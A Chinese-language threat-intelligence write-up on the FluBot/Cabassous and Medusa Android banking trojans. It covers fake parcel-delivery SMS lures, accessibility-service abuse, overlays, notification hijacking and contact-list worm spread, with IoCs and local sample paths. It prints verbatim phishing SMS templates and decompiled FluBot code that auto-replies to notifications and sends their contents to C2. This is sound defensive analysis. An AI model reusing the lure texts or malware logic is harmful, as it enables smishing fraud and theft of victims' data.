# [事件] FluBot与Cabassous假快递短信侧载无障碍覆盖层与通讯录蠕虫

* **攻击类型**：Android 银行木马与短信蠕虫（`FluBot / Cabassous` 假国际快递/语音信箱短信钓鱼 Smishing + 未知来源侧载 + 无障碍覆盖层窃密 + DNS-over-HTTPS 隧道通信 + Android Notification Direct Reply 通知快捷回复劫持 + 全量通讯录短信蠕虫扩散；并发同平台分发 `Medusa / Tanglebot` 银行木马）
* **活跃时间与地区**：2020 年 12 月底 ESET 在西班牙首次发现 → 2021 年 2 月底仅西班牙境内已感染约 **60,000** 台 Android 设备并收割超过 **1,100 万** 个电话号码 → 2021 年 3 月 15 日起针对德国发起定向战役并在数日内致数十名用户受害，同步蔓延至波兰、意大利、荷兰；3.9 版启用 Cloudflare DoH，4.0 版代码针对英国、丹麦、芬兰、瑞典、挪威与日本扩围 → 2022 年 1 月底 ThreatFabric 发现 Cabassous 5.4 版新增通知快捷回复滥用，并与土耳其背景团伙的 `Medusa` 并肩共用同一 Smishing 基础设施（`Medusa` 仅 `FLUDHL` 单战役在 24 天内即感染 **1,784** 台设备，并扩展至美国、加拿大、英国、澳大利亚、新西兰、阿联酋等） → 2022 年 5 月被 Europol 协调 11 国执法机构联合捣毁主基础设施（“假快递短信侧载 + 无障碍覆盖层”范式后续仍持续被其他家族复刻，如 `TeaBot / Anatsa`）。
* **涉事软件与样本**：
  * **恶意家族**：`Cabassous`（又名 `FluBot`；ESET 检出名 `Android/TrojanDropper.Agent` 变体）、并发同渠道家族 `Medusa`（又名 `Tanglebot`，后台面板名 `Ankatras`，僵尸标签 `FLUVOICE`、`FLUFLASH`、`FLUDHL`、`VIDEO`、`CRICKET`、`SIFIRIBNELIK`、`PURO`）
  * **伪装应用与盗用包名（ThreatFabric 披露 IoCs）**：
    * `Cabassous (FluBot)`：`DHL`（盗用 `com.tencent.mobileqq`，SHA-256：`df98a8b9f15f4c70505d7c8e0c74b12ea708c084fbbffd5c38424481ae37976f`）、`Flash Player`（盗用 `com.tencent.mobileqq`，SHA-256：`2213a4d0a8d3752ce6edde18c2562478dc73c2c618842ca7b158282a0e525972`）、`Amazon Locker`（盗用 `com.autonavi.minimap`，SHA-256：`b2dafc4faea81f4addf1ac3a295627e9f7e1d36efa2a8b82a813d853cfcf87c4`）、`Voicemail`（盗用 `com.qiyi.video`，SHA-256：`a685fbeedd05341f0da64b774142c48ba68193a2a68fa42b3341038c26057e7c`）
    * 并肩分发的 `Medusa` 样本：`Video Player`（`com.xwlbouply.dbhxzcsgw`，SHA-256：`fe3d38316dc38a4ec63eac80e34cb157c9d896460f9b7b3bfbd2cec4e2cb8cdc`）、`DHL`（`com.iqiyi.i18n`，SHA-256：`d83a06d5a41dd56b6cd3e9c3afef850ab07f176ae8f005759edb242daf7b9f38`）、`Voicemail`（`com.qq.reader`，SHA-256：`e2db34355df77e3c95e291a1374e4ba6a75d0da471ab9f929b9ef3424f824421`）、`Flash Player`（`com.thestore.main`，SHA-256：`75f1bebe19feba3914a7bbf95a8ce742cb709658c2105cf2ebe8cf7ef0c43f23`）、`Amazon Locker`（`com.autonavi.minimap`，SHA-256：`b259fa47fc27728675a2629b98fbe4bb73c0b2216797a154f58c85f7578b3f4d`）
  * **关联本地实样（盗用爱奇艺包名冒充 `DHL`）**：包名 `com.iqiyi.i18n`，桌面显示名 `DHL`，`sharedUserId=jxvomWxSCcZRYWSi.uid.shared`，无障碍描述 `"/ DHL /"`，SHA-256：`a959108ec8f93ee4c71e588236788d17372f9d61b8f71a509a776f097889f36b`（体积 `5,252,497` 字节，本地样本总库：`样本总库_All_Samples/01_高危权限诱导_Permission_Inducement/Android/malicious_samples/payloads/FluBot_a959108ec8f93ee4.apk`）
  * **钓鱼短信分发域与 C2 基础设施**：
    * 短信短链与落地页域名：`gdtmtx[.]com/4/`、`witheaseappareloptin[.]com/app/`、`ekremakin[.]org/pack/`、`visotka[.]in/pack/`、`sekolahalmunasemarang[.]sch[.]id/url/`
    * `Cabassous` C2 域名：`fpuacswjcgpcxoe[.]ru`、`ueihtnoujbedjiu[.]ru`、`umxkexskgtctvws[.]cn`（结合 DGA 与 Cloudflare DNS-over-HTTPS 隧道解析）
    * `Medusa` C2：`essesessssssss[.]top`（`sock.essesessssssss.top:20027`）、`nmnmnmfsamsfan[.]xyz:20027`、`unknknknnkknkknnk[.]xyz:20027`、`pembesir[.]xyz:20027`、`asfsafsakjfkjsa[.]xyz:20027`
  * **高危权限**：`BIND_ACCESSIBILITY_SERVICE`、`BIND_NOTIFICATION_LISTENER_SERVICE`、`QUERY_ALL_PACKAGES`、`READ_CONTACTS`、`READ_SMS`、`RECEIVE_SMS`、`SEND_SMS`、`MediaProjection`

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：假冒国际/本地快递物流短信（Smishing）定向引流

* **行为序列与强迫交互**：
  1. 攻击者通过自动化短信服务大批量发送伪装为国际或地区物流公司（DHL、FedEx、UPS、Correos、NACEX 等）的包裹异常或派送通知短信，并按目标国家语言动态切换文本模板（例如 2021 年 3 月 15 日面向德国投送德语快递短信，面向西班牙投送 `NACEX` 包裹缺失通知等）。
  2. 短信中嵌入可点击短链（如 `gdtmtx[.]com/4/`、`witheaseappareloptin[.]com/app/`、`ekremakin[.]org/pack/`、`visotka[.]in/pack/`、`sekolahalmunasemarang[.]sch[.]id/url/`），催促用户立即查看物流状态或重设派送日期，否则包裹将被退回。
* **真实诱骗原话 / 界面文案**：

> **【ESET 实测捕获的假快递钓鱼短信原话】**
> * 德国战役短信截图原话（德语）：`"Ihr Paket kommt an, verfolgen Sie es hier: https://t.../t/?tn2rgmb5cee"`（“您的包裹即将到达，请在此追踪：……”；ESET 文中对应英文为 `"Your package is arriving, track it here."`）
> * UPS 追踪诱饵：`"UPS: Your package is arriving. UPS online tracking: gdtmtx[.]com/4/"`（“UPS：您的包裹即将到达。UPS 在线追踪：gdtmtx[.]com/4/”）
> * 限期退回胁迫：`"Hello {username}. Please confirm your delivery details today, or your package will be returned: witheaseappareloptin[.]com/app/"`（“您好 {username}。请于今日确认您的收货详情，否则您的包裹将被退回：witheaseappareloptin[.]com/app/”）
> * 驿站自提诱饵：`"Hello, your shipment was delivered on 05/03-2021 to the shipping depot. See where you can pick up your package here: ekremakin[.]org/pack/"`（“您好，您的货件已于 2021 年 3 月 5 日送达配送站。在此查看取件地点：ekremakin[.]org/pack/”）
> * 西班牙 NACEX 仿冒短信：`"NACEX ADVISES: THE STATUS OF PACKAGE 303/03445873 ABSENT WITH NOTICE. YOU CAN MANAGE FROM visotka[.]in/pack/ OR TLF.936372200"`（“NACEX 通知：包裹 303/03445873 状态为投递未遇已留通知。您可通过 visotka[.]in/pack/ 或致电 936372200 处理”）
> * 重约派送日期诱饵：`"We weren’t able to deliver your package. Click on the link to create a new delivery date: sekolahalmunasemarang[.]sch[.]id/url/"`（“我们未能派送您的包裹。点击链接以重新安排派送日期：sekolahalmunasemarang[.]sch[.]id/url/”）

![阶段 1 实景（报告原图）：ESET 捕获的德国 FluBot 假快递钓鱼短信实拍界面（“Ihr Paket kommt an, verfolgen Sie es hier”）](../../../../assets/report_screenshots/p1_perm/www-eset-com-4f3fb33881_6c5a924f.png)

#### 阶段 2：按设备平台分流侧载快递 APK 或诱导 iPhone 访客填写奖励问卷

* **行为序列与强迫交互**：
  1. 受害者点击短信链接后，落地页根据设备类型实施分流：对于 **Android** 访客，页面高仿 DHL、FedEx、UPS 等物流官网，诱导用户从官方应用商店之外下载安装携带 FluBot 载荷的伪装快递应用 APK。
  2. 对于 **iPhone（iOS）** 访客，由于无法直接侧载恶意安装包，钓鱼落地页转而将其重定向至虚假的 **Amazon 问卷调查** 钓鱼页面，以“领取奖励”为诱饵直接套取受害者的信用卡详细信息。
* **真实诱骗原话 / 界面文案**：

> **【原文转述话术】**
> * 面向 Android 访客，落地页伪装为 DHL、FedEx 或 UPS 等物流企业页面诱导下载安装对应快递追踪 App；面向 iPhone 访客，则弹出假冒 Amazon 客户问卷，承诺给予奖励并要求填写信用卡信息。

#### 阶段 3：占位描述弱化警示，诱导开启无障碍服务并禁用内置防护

* **行为序列与强迫交互**：
  1. 恶意快递 APK（如 `FedEx`、`DHL` 等）安装启动后，立即要求用户前往系统设置开启 **Accessibility Services（无障碍服务）** 权限，并在获得权限后阻断卸载与安装安全软件、禁用系统内置防护。
  2. 结合本地关联实样 `DHL`（`com.iqiyi.i18n`，`a959108ec8f9`）真机 UTG 实测：该样本盗用爱奇艺国际版包名伪装成 `DHL` 快递，通过状态栏常驻通知及底部 Toast 提示将用户引至系统无障碍列表 `DOWNLOADED APPS -> DHL`；其 `android:description` 故意写作斜杠包裹的占位词 `"/ DHL /"` 弱化系统警告提示，当点击列表项后触发系统高危风险对话框 `"Allow DHL to have full control of your device?"`（该实样在真机点 `Deny` 后保留顶部/底部持续引导通知，未采用强制死循环）。
* **真实诱骗原话 / 界面文案**：

> **【本地实样 `DHL`（`a959108ec8f9`）系统设置引导与无障碍占位文案】**
> * 底部 Toast 寻路指引：`"Please activate DHL from Settings -> Accessibility -> Installed Services / Downloaded Services"`（“请从‘设置 -> 无障碍 -> 已安装的服务 / 已下载的服务’中激活 DHL”）
> * 无障碍服务描述（`android:description`）：`"/ DHL /"`

![阶段 3 实景（本机实拍）：FluBot 伪装 DHL（盗用 com.iqiyi.i18n，a959108ec8f9）在系统无障碍列表中显示为 DHL（Off）](../../../../assets/samples/android/a959108ec8f9_raw_frame.png)

![阶段 3 实景（本机实拍）：FluBot 伪装 DHL（a959108ec8f9）无障碍列表、“/ DHL /”占位描述、系统完全控制警告及底部“Installed Services / Downloaded Services”引导提示 7 帧 UTG 序列](../../../../assets/samples/android/a959108ec8f9_utg_storyboard.png)

#### 阶段 4：金融覆盖层窃密、Notification Direct Reply 通知劫持与通讯录蠕虫外扩

* **行为序列与强迫交互**：
  1. 潜伏期内，Cabassous / FluBot 通过 DGA 算法与 Cloudflare DNS-over-HTTPS（DoH）隧道解析并回连 C2 服务器，扫描设备已安装的银行及加密货币钱包应用包名（在 Cabassous.D 配置中重点覆盖英国、澳大利亚、新西兰及阿联酋等地银行与加密交易所）。
  2. 当受害者打开配置列表中的目标银行或加密应用时，木马利用无障碍服务叠加高仿登录覆盖层（overlay）窃取账户密码与敏感凭据。
  3. **Cabassous 5.4 新增 Notification Direct Reply（通知快捷回复）劫持**：2022 年 1 月底发现的 5.4 版本成为首个在拦截通知的同时滥用 Android Nougat 快捷回复特性的银行木马——木马每分钟向 C2 回传收到的通知统计与正文（`LOG,NOTIF,`），并根据 C2 下发的响应模板替换 `%APP%`、`%TITLE%`、`%TEXT%` 占位符，直接通过 `PendingIntent` 代用户在通知栏完成快捷回复并调用 `cancelNotification` 清除原通知，既可用于自动签批欺诈交易通知，也可通过社交应用通知向联系人发送钓鱼短链。
  4. 与此同时，在同一 Smishing 分发渠道下并肩投递的 `Medusa / Tanglebot`（Ankatras 面板标记 `FLUVOICE`、`FLUFLASH`、`FLUDHL`）借助无障碍脚本引擎（`fillfocus`、`fid_click`、`text_click`、`ges` 等）与全局控件树抓取（`getInfoAboutNode`），对被操作者标为 `"BANK"` 的任意银行应用实施半自动转账（semi-ATS）、锁屏图案窃取（`stealPattern`）与音视频流控。
  5. 最后，FluBot 提取受害设备全量通讯录，把受害手机变为发信节点向所有联系人持续群发同款假快递/语音信箱钓鱼短信，实现裂变扩散。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体金融覆盖层或通知回复模板内容（由 C2 服务端在运行期动态下发 `notifResponse` 字符串模板与注入页）。

---


![阶段 1 实景（报告原图）：Europol EC3 发布的 FluBot 恶意软件四阶段攻击链路与感染特征官方信息图](../../../../assets/report_screenshots/p1_perm/www-europol-europa-eu-27cbb1d123_fc136381.png)

![阶段 2 实景（本机实拍）：FluBot Voicemail86.apk（df5944f91906）首屏弹出“Action Required ( 1/2 )”伪安装前提单按钮胁迫弹窗](../../../../assets/samples/android/df5944f91906_emu_step1.png)

![阶段 2 实景（同序列真实系统/机制参照）：系统无障碍列表页顶部叠加“Update / Attention required”悬浮提示卡及后台运行弹窗（d079d95e295d）](../../../../assets/samples/android/d079d95e295d_emu_step2.png)

![阶段 2 实景（本机实拍）：FluBot 冒用新浪微博包名实样（a778818cc08d）真机弹出“Action Required”强制授权弹窗](../../../../assets/samples/android/a778818cc08d_raw_frame.png)

![阶段 2 实景（本机实拍）：FluBot 实样（a778818cc08d）从“Action Required”诱导、跳转无障碍设置、系统完全控制警告（Deny）到 2.0s/10.5s 拒权死循环 8 帧 UTG 全链路](../../../../assets/samples/android/a778818cc08d_utg_storyboard.png)


![阶段 1 实景（报告原图）：FluBot 英语、德语及意大利语假快递钓鱼短信诱饵样本汇总](../../../../assets/report_screenshots/p1_perm/www-proofpoint-com-31ee8a696e_e2d94b43.png)

![阶段 3 实景（报告原图）：FluBot 假 FedEx 应用两步连环弹窗诱导开启无障碍服务与通知访问权限全过程](../../../../assets/report_screenshots/p1_perm/www-proofpoint-com-31ee8a696e_eca6ec7c.png)


![阶段 4 实景（报告原图）：FluBot 界面覆盖钓鱼实拍，左为仿冒西班牙 Cajamar 网银的 WebView 假登录页，右为冒充「Google Play Verification」套取银行卡信息的钓鱼表单](../../../../assets/report_screenshots/p1_perm/therecord-media-9345c165ba_57c7528a.png)

![阶段 4 实景（报告原图）：PRODAFT 研究人员追踪获取的 FluBot C2 控制面板俄语嘲讽欢迎页截图](../../../../assets/report_screenshots/p1_perm/therecord-media-9345c165ba_f99179c7.png)


![阶段 1 实景（报告原图）：伪冒 Deutsche Post 的德语短信钓鱼诱骗界面，发信号码 +49 157 74112908，诱导点击 manyuegsyuan.com 链接确认待处理包裹信息](../../../../assets/report_screenshots/p1_perm/www-lookout-com-b191c4e948_d9982e56.png)

### 真实样本静态逆向与代码对抗特征

* **Cabassous (FluBot) 5.4 通知快捷回复（Notification Direct Reply）劫持源码（ThreatFabric 披露）**：
  * 核心类通过继承 `NotificationListenerService` 的 `onNotificationPosted` 方法截获系统通知，将 `%APP%`、`%TITLE%`、`%TEXT%` 替换为 C2 下发的 `notifResponse` 并触发快捷回复动作，随后记录并消除原通知：

```java
public void onNotificationPosted(StatusBarNotification sbn) {
    super.onNotificationPosted(sbn);
    ...
    String title = sbn.getNotification().extras.getString("android.title");
    String text = sbn.getNotification().extras.getString("android.text");
    String packageName = sbn.getPackageName();
    Long timeout = (Long) p91564b42.notificationsTimeLogger.get(packageName);
    ...
    if (v2 != null && (p91564b42.notifResponse != null && !p91564b42.notifResponse.isEmpty())) {
        try {
            if (((long) timeout) == 0L) {
                p91564b42.notificationsTimeLogger.put(packageName, Long.valueOf(System.currentTimeMillis()));
                Integer sent2package = (Integer) p91564b42.notificationsCounter.get(packageName);
                if (sent2package == null) {
                    sent2package = (int) 0;
                }
                p91564b42.notificationsCounter.put(packageName, Integer.valueOf(((int) sent2package) + 1));
                String appName = pd8474166.getAppName(this, packageName);
                String v8 = p91564b42.notifResponse.replaceAll("%APP%", appName);
                p91564b42.notifResponse = v8;
                String v8_1 = v8.replaceAll("%TITLE%", title);
                p91564b42.notifResponse = v8_1;
                p91564b42.notifResponse = v8_1.replaceAll("%TEXT%", text);
                v2.f(this.getApplicationContext(), p91564b42.notifResponse);
            } else if (System.currentTimeMillis() - ((long) timeout) > 2000L) {
                p91564b42.notificationsTimeLogger.put(packageName, Long.valueOf(0L));
            }
        } catch (PendingIntent.CanceledException v1) {}
    }
    if (p7e1b9eb1.isInterceptingNotif()) {
        p53cba4f5.sendToC2("LOG,NOTIF," + title + ": " + text, Boolean.valueOf(true));
        this.cancelNotification(sbn.getKey());
    }
}
```

* **并肩分发家族 `Medusa` 的锁屏图案与活动窗口节点抓取特征（ThreatFabric 披露）**：
  * `stealPattern` 监控 `com.android.systemui:id/lockPatternView` 节点边界坐标序列化为 JSON 上传；`getInfoAboutNode` 递归提取控件文本（`"t"`）、内容描述（`"cd"`）、资源 ID（`"r"`）、密码字段标记（`"pass"`）与可见性（`"vis"`），配合 `home_key`、`ges`、`fid_click`、`text_click`、`scrshot_key`、`notification_key`、`lock_key`、`back_key` 等无障碍脚本指令驱动半自动转账。
* **跨应用包名劫持与本地实样 `a959108ec8f9` 逆向特征**：
  * `Cabassous` 与 `Medusa` 批量盗用中国主流应用包名以混淆信誉库（包括 `com.tencent.mobileqq`、`com.autonavi.minimap`、`com.qiyi.video`、`com.iqiyi.i18n`、`com.qq.reader`、`com.thestore.main`），而桌面展示名则设置为 `DHL`、`Flash Player`、`Amazon Locker`、`Voicemail` 等欧美常见应用名。
  * 本地实样 `a959108ec8f9`（包名 `com.iqiyi.i18n`，桌面名 `DHL`）采用随机化 `sharedUserId=jxvomWxSCcZRYWSi.uid.shared`、短随机组件名混淆（如 `p4c4a83bb`、`p05f9560f`）及 5 个无 `intent-filter` 隐藏 Activity，并通过 `MultidexPacker` 在 `attachBaseContext` 阶段解密载荷；Manifest 声明 21 项权限（含 `BIND_ACCESSIBILITY_SERVICE`、`QUERY_ALL_PACKAGES`、`READ_CONTACTS`、`READ_SMS`、`RECEIVE_SMS`）与 1 份内嵌 HTML/JS 资产，DEX 明文命中 `AccessibilityNodeInfo`、`AccessibilityService` 与 `MediaProjection`。

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：
  * [ESET Research: Android Banking Trojan FluBot Impersonates International Logistics Companies](https://www.eset.com/blog/en/home-topics/device-protection/flubot-android-logistics-scam)
  * [ThreatFabric: Partners-in-Crime — Medusa and Cabassous (FluBot) Attack Banks Side-by-Side](https://www.threatfabric.com/blogs/partners-in-crime-medusa-cabassous)
  * [Europol: Takedown of SMS-Based FluBot Spyware Infecting Android Phones](https://www.europol.europa.eu/media-press/newsroom/news/takedown-of-sms-based-flubot-spyware-infecting-android-phones)
* **真实下载样本**：
  * `FluBot`（盗用 `com.iqiyi.i18n` 伪装 `DHL`）：[FluBot_iQIYI_DHLSlash_a959108e.md](../../01_%E5%86%B7%E5%90%AF%E5%8A%A8%E5%8D%95%E6%AD%A5%E9%98%BB%E6%96%AD%E4%B8%8E%E6%8B%92%E6%9D%83%E6%AD%BB%E5%BE%AA%E7%8E%AF/%E5%B7%A5%E5%85%B7%E8%BD%AF%E4%BB%B6%E4%B8%8E%E6%96%87%E6%A1%A3%E6%B8%85%E7%90%86/%5Bsample%5D%20FluBot_iQIYI_DHLSlash_a959108e.md) | 完整 SHA-256：`a959108ec8f93ee4c71e588236788d17372f9d61b8f71a509a776f097889f36b` | 本地样本总库路径：`样本总库_All_Samples/01_高危权限诱导_Permission_Inducement/Android/malicious_samples/payloads/FluBot_a959108ec8f93ee4.apk`
* `Voicemail86.apk`（`FluBot`）：[Android_FluBot_Voicemail86_HijacksWiFiMasterKeyPkg_df5944f9.md](../../05_%E5%88%86%E6%AD%A5%E5%9B%BE%E6%96%87%E4%B8%8E%E5%8F%97%E9%99%90%E8%AE%BE%E7%BD%AE%E8%A7%A3%E9%94%81%E5%BC%95%E5%AF%BC/%E9%80%9A%E4%BF%A1%E4%BC%9A%E8%AE%AE%E4%B8%8E%E5%AE%A2%E6%9C%8D%E6%94%AF%E6%8C%81/%5Bsample%5D%20Android_FluBot_Voicemail86_HijacksWiFiMasterKeyPkg_df5944f9.md) | 完整 SHA-256：`df5944f9190614f04a8818a50438dfaf3339fa95289cdc0af54f8f239eb253fd` | 本地样本总库路径：`样本总库_All_Samples/01_高危权限诱导_Permission_Inducement/Android/malicious_samples/raw_archives/FluBot_df5944f91906_df5944f9190614f04a8818a50438dfaf3339fa95289cdc0af54f8f239eb253fd.zip`、`样本总库_All_Samples/01_高危权限诱导_Permission_Inducement/Android/malicious_samples/payloads/FluBot_df5944f9190614f0.apk`
* `Voicemail`（`com.sina.weibo` 冒用变体）：[FluBot_com.sina.weibo_a778818c.md](../../01_%E5%86%B7%E5%90%AF%E5%8A%A8%E5%8D%95%E6%AD%A5%E9%98%BB%E6%96%AD%E4%B8%8E%E6%8B%92%E6%9D%83%E6%AD%BB%E5%BE%AA%E7%8E%AF/%E9%80%9A%E4%BF%A1%E4%BC%9A%E8%AE%AE%E4%B8%8E%E5%AE%A2%E6%9C%8D%E6%94%AF%E6%8C%81/%5Bsample%5D%20FluBot_com.sina.weibo_a778818c.md) | 完整 SHA-256：`a778818cc08d213d1f66db5fa8b34aabc862569ecb99fd1aea37ff6ccab48400` | 本地样本总库路径：`样本总库_All_Samples/01_高危权限诱导_Permission_Inducement/Android/malicious_samples/raw_archives/FluBot_a778818cc08d_a778818cc08d213d1f66db5fa8b34aabc862569ecb99fd1aea37ff6ccab48400.zip`、`样本总库_All_Samples/01_高危权限诱导_Permission_Inducement/Android/malicious_samples/payloads/FluBot_a778818cc08d213d.apk`
* [FluBot Android Malware Spreading Rapidly Through Europe, May Hit U.S. Soon - Proofpoint](https://www.proofpoint.com/us/blog/threat-insight/flubot-android-malware-spreading-rapidly-through-europe-may-hit-us-soon)
* [Massive FluBot (Cabassous) Botnet Infects 60,000 Android Smartphones via SMS Worm & Accessibility Unlock - The Record](https://therecord.media/massive-flubot-botnet-infects-60000-android-smartphones)
* [Flubot Smishing - Lookout](https://www.lookout.com/threat-intelligence/article/flubot-smishing)
